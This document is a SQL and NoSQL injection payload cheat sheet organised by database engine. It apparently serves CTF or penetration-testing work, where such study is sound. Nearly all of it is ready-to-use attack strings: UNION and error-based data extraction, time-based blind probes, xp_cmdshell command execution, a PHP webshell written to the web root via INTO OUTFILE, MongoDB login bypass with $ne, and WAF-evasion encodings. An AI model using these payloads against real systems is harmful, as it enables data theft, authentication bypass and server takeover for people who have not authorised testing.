# SQL Injection — cookbook by technology

Golden rule: detect the stack BEFORE injecting (Server/X-Powered-By headers, .aspx/.php/.jsp
extension, errors, ASP.NET_SessionId/PHPSESSID/JSESSIONID cookies). The syntax varies per database.

## Universal detection
- Single quote → 500 error or exception.
- `' or '1'='1` and `' or '1'='2` → DIFFERENT responses = probable boolean-based.
- Timing: MySQL `' or sleep(5)-- -`; MSSQL `'; waitfor delay '0:0:5'--`; PostgreSQL
  `'; select pg_sleep(5)--`; Oracle `'||dbms_pipe.receive_message('a',5)||'`.
- Ascending order by: `1 order by 1`, `2`, `3`... until an error = number of columns.

## MySQL / MariaDB
- UNION: `1 union select null,version(),null-- -` (expand columns according to order by).
- Enumerate: `union select table_name from information_schema.tables where table_schema=database()`.
- Columns: `information_schema.columns where table_name='users'`.
- File write (lab, FILE privilege): `' union select '<?php echo 1 ?>','' into outfile '/var/www/html/x.php'-- -`.
- Typical errors: "You have an error in your SQL syntax", "mysql_fetch".

## MSSQL
- `'; exec master..xp_cmdshell 'whoami'--` (only with authorization; often disabled).
- Conversion error to extract: `' and 1=(select top 1 db_name())--` (the int conversion fails,
  showing the value).
- Enumerate: `select name from sys.databases`, `sys.tables`, `syscolumns`.
- Typical errors: "Microsoft OLE DB", "SQLServer JDBC", "Unclosed quotation mark".

## PostgreSQL
- Casting error exfiltrates: `' and 1=cast((select current_database()) as int)--` → "invalid input
  syntax for integer: db".
- Enumerate: `information_schema.tables`, `pg_tables`.
- Typical errors: "ERROR: syntax error at or near", "pg_query".

## Oracle
- No UNION without FROM: use `from dual`. Enumerate: `all_tables`, `user_tables`, `all_tab_columns`.
- Banner: `select banner from v$version`.
- Typical errors: "ORA-00933", "ORA-01756".

## NoSQL (MongoDB)
- JSON body: `{"user":{"$ne":""},"pass":{"$ne":""}}` → login without credentials if the parser is
  Mongo.
- `{"$regex":"^a"}` to extract character by character (blind).
- URL query: `?user[$ne]=&pass[$ne]=` (PHP-style arrays).

## Going deeper
- Blind boolean: compare length/status between `' and 1=1` and `' and 1=2`; binarize with substr.
- Blind by time: stepped sleep (1s, 5s) to confirm real execution.
- Second-order: payload injected in one field (registration) that triggers in another query
  (login/lookup).
- WAF: double encoding (%2527), MySQL inline comments `/*!50000union*/`, line breaks.
- Always confirm with REAL data (table name, hash, email) before flag_flow — an isolated error is
  weak evidence; crossed-over data is proof.
